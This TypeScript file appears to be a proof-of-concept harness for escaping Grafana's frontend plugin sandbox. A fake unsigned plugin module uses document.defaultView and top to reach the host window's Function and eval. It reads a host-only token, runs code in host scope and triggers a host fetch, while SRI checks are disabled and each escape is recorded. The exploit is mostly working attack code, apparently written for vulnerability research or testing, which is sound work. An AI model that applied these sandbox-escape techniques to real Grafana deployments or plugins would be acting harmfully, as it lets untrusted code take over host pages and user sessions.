import { config } from '@grafana/runtime';
import { importPluginModuleInSandbox } from 'app/features/plugins/sandbox/sandboxPluginLoader';
import { shouldLoadPluginInFrontendSandbox } from 'app/features/plugins/sandbox/sandboxPluginLoaderRegistry';

const PLUGIN_ID = 'community-escape-plugin';
const HOST_TOKEN = 'host-only-token';

type PluginReport = {
  functionToken: string | null;
  evalToken: string | null;
  topToken: string | null;
  bareTopToken: string | null;
  functionError: string | null;
  evalError: string | null;
  locationError: string | null;
  topError: string | null;
  bareTopError: string | null;
};

declare global {
  interface Window {
    __hostOnlyToken?: string;
    __sandboxHostFetches?: string[];
    __sandboxEscapeResult?: unknown;
  }
}

function pluginSource(): string {
  // Fetched by getPluginCode and passed through patchPluginAPIs before evaluate.
  // The attack uses document.defaultView and top, which that rewrite does not touch.
  return [
    'define([], function () {',
    '  var result = {',
    '    functionToken: null, evalToken: null, topToken: null, bareTopToken: null,',
    '    functionError: null, evalError: null, locationError: null, topError: null, bareTopError: null',
    '  };',
    '  var view = document.defaultView;',
    '  try {',
    '    result.functionToken = view.Function("return globalThis.__hostOnlyToken")();',
    '    view.Function("sandboxEscapeHostFunctionRan = 1")();',
    '  } catch (e) { result.functionError = String(e && e.message || e); }',
    '  try {',
    '    result.evalToken = view.eval("globalThis.__hostOnlyToken");',
    '    view.eval("sandboxEscapeHostEvalRan = 1");',
    '  } catch (e) { result.evalError = String(e && e.message || e); }',
    '  try {',
    '    view.location.href = "javascript:sandboxEscapeHostLocationRan=1";',
    '  } catch (e) { result.locationError = String(e && e.message || e); }',
    '  try {',
    '    result.topToken = view.top.Function("return globalThis.__hostOnlyToken")();',
    '    view.top.Function("sandboxEscapeHostTopFunctionRan = 1; fetch(\\"/__sandbox_host_probe__\\")")();',
    '  } catch (e) { result.topError = String(e && e.message || e); }',
    '  try {',
    '    result.bareTopToken = top.Function("return globalThis.__hostOnlyToken")();',
    '    top.Function("sandboxEscapeHostBareTopFunctionRan = 1")();',
    '  } catch (e) { result.bareTopError = String(e && e.message || e); }',
    '  return result;',
    '});',
  ].join('\n');
}

window.__sandboxHostFetches = [];
const originalFetch = window.fetch.bind(window);
window.fetch = async (input: RequestInfo | URL, init?: RequestInit) => {
  const url = typeof input === 'string' ? input : input instanceof URL ? input.href : input.url;
  if (url.includes('/__sandbox_host_probe__')) {
    window.__sandboxHostFetches!.push(url);
    return new Response('ok');
  }
  if (url.includes('/public/plugins/' + PLUGIN_ID + '/module.js')) {
    return new Response(pluginSource(), {
      status: 200,
      headers: { 'content-type': 'application/javascript' },
    });
  }
  return originalFetch(input, init);
};

config.buildInfo = { ...(config.buildInfo || {}), env: 'production' } as typeof config.buildInfo;
config.enableFrontendSandboxForPlugins = [PLUGIN_ID];
config.featureToggles = { ...(config.featureToggles || {}), pluginsSriChecks: false };
config.appSubUrl = '';
config.pluginsCDNBaseURL = '';
config.panels = {
  [PLUGIN_ID]: {
    id: PLUGIN_ID,
    type: 'panel',
    name: 'Community escape plugin',
    module: '/public/plugins/' + PLUGIN_ID + '/module.js',
    moduleHash: '',
  },
} as typeof config.panels;

function text(value: unknown): string | null {
  return value == null ? null : String(value);
}

async function main() {
  window.__hostOnlyToken = HOST_TOKEN;
  const sandboxEligible = await shouldLoadPluginInFrontendSandbox({ pluginId: PLUGIN_ID });
  if (!sandboxEligible) {
    throw new Error('unsigned plugin in enableFrontendSandboxForPlugins was not loaded in the sandbox');
  }

  const raw = (await importPluginModuleInSandbox({ pluginId: PLUGIN_ID })) as PluginReport;
  const host = window as unknown as Record<string, unknown>;
  const report: PluginReport = {
    functionToken: text(raw.functionToken),
    evalToken: text(raw.evalToken),
    topToken: text(raw.topToken),
    bareTopToken: text(raw.bareTopToken),
    functionError: text(raw.functionError),
    evalError: text(raw.evalError),
    locationError: text(raw.locationError),
    topError: text(raw.topError),
    bareTopError: text(raw.bareTopError),
  };

  window.__sandboxEscapeResult = {
    loaded: true,
    sandboxEligible,
    report,
    host: {
      functionRan: host.sandboxEscapeHostFunctionRan === 1,
      evalRan: host.sandboxEscapeHostEvalRan === 1,
      locationRan: host.sandboxEscapeHostLocationRan === 1,
      topRan: host.sandboxEscapeHostTopFunctionRan === 1,
      bareTopRan: host.sandboxEscapeHostBareTopFunctionRan === 1,
      fetchFromHost: window.__sandboxHostFetches!.length > 0,
      sawHostTokenFromDefaultViewTop: report.topToken === HOST_TOKEN,
      sawHostTokenFromTop: report.bareTopToken === HOST_TOKEN,
      sawHostTokenFromDefaultViewFunction: report.functionToken === HOST_TOKEN,
      sawHostTokenFromDefaultViewEval: report.evalToken === HOST_TOKEN,
    },
  };
}

main().catch((error) => {
  window.__sandboxEscapeResult = {
    loaded: false,
    error: String(error && (error as Error).stack ? (error as Error).stack : error),
  };
});
